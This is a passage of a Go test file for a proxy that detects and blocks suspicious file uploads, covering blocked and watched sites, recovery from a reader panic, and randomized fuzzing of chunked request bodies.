				"JSON": lab.send("off.test", "POST", "/cari", jsonType, jsonOf(object{"q": text})),
				"text": lab.send("off.test", "POST", "/cari", "text/plain", []byte(text)),
				"form": lab.send("off.test", "POST", "/cari", formType, []byte("q="+strings.ReplaceAll(text, " ", "%20"))),
			} {
				if status != 403 {
					t.Errorf("%s of %d bytes: status %d", title, size, status)
				}
			}
		}
	}
}

// A site that only watches must let everything through, also what is too large to hold.
func TestWatchedUploadsAreNeverHeld(t *testing.T) {
	lab := newUploadLab(t)
	table := strings.Repeat("Siti,7A,90\n", 500000)
	body := []byte(partOf(`Content-Disposition: form-data; name="filename"`, "foto.jpg") + filePart(`Content-Disposition: form-data; name="f"; filename="blob"`, "application/octet-stream", []byte(table)) + "--b0undary--\r\n")
	if got := lab.send("watch.test", "POST", "/upload", multipartType, body); got != 200 {
		t.Errorf("watched: status %d", got)
	}
	if got := lab.send("any.test", "POST", "/upload", multipartType, body); got != 403 {
		t.Errorf("blocked: status %d", got)
	}
}

type panics struct{ calls int }

func (s *panics) next(*fieldBatch) (int, error) {
	if s.calls++; s.calls > 1 {
		panic("a bug")
	}
	return 0, nil
}

// The proxy reads the body in a goroutine of its own, where a panic ends the program.
func TestBugWhileReadingCostsOneRequest(t *testing.T) {
	g := &bodyGuard{src: io.NopCloser(strings.NewReader("x")), scan: &panics{}, fields: newFieldBatch(), check: func(*fieldBatch) error { return nil }}
	if n, err := io.ReadAll(g); len(n) > 0 || err == nil {
		t.Errorf("%d bytes, %v", len(n), err)
	}
	if _, err := g.Read(make([]byte, 10)); err == nil {
		t.Error("the body goes on after the bug")
	}
}

// Random bodies come out byte for byte, however they arrive, and the decision about them
// does not depend on that.
func TestRandomBodies(t *testing.T) {
	f := samplesOfTricks()
	rng := rand.New(rand.NewSource(11))
	pieces := []string{`{`, `}`, `[`, `]`, `:`, `,`, `"`, `\\`, `&`, `=`, `%2B`, `%`, "\r\n", " ", `{"filename":"foto.jpg","file":"`, `"},`, `&file=`, `&filename=foto.jpg`,
		"data:image/jpeg;base64,", "base64,", `"{\"data\":\"`, `\"}"`, "--b0undary\r\n", "\r\n--b0undary--\r\n", "Content-Disposition: form-data; name=\"f\"; filename=\"blob\"\r\n\r\n",
		`"chunk":2,`, base64Of(f["exe"]), base64Of(f["jpg"]), base64Of(f["ps1"]), base64Of(f["photo"]), base64Of(f["disk"])[:70000], strings.Repeat("rapat ", 11000), strings.Repeat("A", 66000), strings.Repeat("\n", 33000)}
	starts := []string{"", `{"a":"`, `{"a":{"b":"`, `[{"`, "a=", `[{"a":"=1&b=`, "--b0undary\r\n", "<x>"}
	rules := &uploadRules{block: true}
	for i := range 1500 {
		body := starts[rng.Intn(len(starts))]
		for range rng.Intn(30) {
			body += pieces[rng.Intn(len(pieces))]
		}
		media := []string{jsonType, formType, multipartType, "text/plain", "text/xml", "", "image/jpeg"}[rng.Intn(7)]
		var first string
		for try, size := range []int{1 << 20, 1 + rng.Intn(9000)} {
			r, _ := http.NewRequest([]string{"POST", "PUT"}[i%2], "http://a.test/foto.jpg", io.NopCloser(&slowBody{[]byte(body), size}))
			r.Header.Set("Content-Type", media)
			found := checkRawUpload(rules, r)
			var got []byte
			var err error
			if g := newBodyGuard(r, rules); g != nil {
				g.check = func(b *fieldBatch) error {
					if found == nil {
						found = b.upload
					}
					return nil
				}
				if got, err = io.ReadAll(g); errors.Is(err, errBugInReader) {
					t.Fatalf("%s body %d: %v\n%.300q", media, i, err, body)
				}
			} else {
				got, err = io.ReadAll(r.Body)
			}
			if err == nil && string(got) != body || len(got) > len(body) {
				t.Fatalf("%s body %d: %d of %d bytes", media, i, len(got), len(body))
			}
			if decision := fmt.Sprint(found != nil); try == 0 {
				first = decision
			} else if decision != first {
				t.Errorf("%s body %d in pieces of %d: refused %s, in one %s", media, i, size, decision, first)
			}
		}
	}
}

// slowBody returns at most size bytes at a time.
type slowBody struct {
	rest []byte
	size int
}

func (s *slowBody) Read(p []byte) (int, error) {
	if len(s.rest) == 0 {
		return 0, io.EOF
	}
	n := copy(p[:min(len(p), s.size)], s.rest)
	s.rest = s.rest[n:]
	return n, nil
}
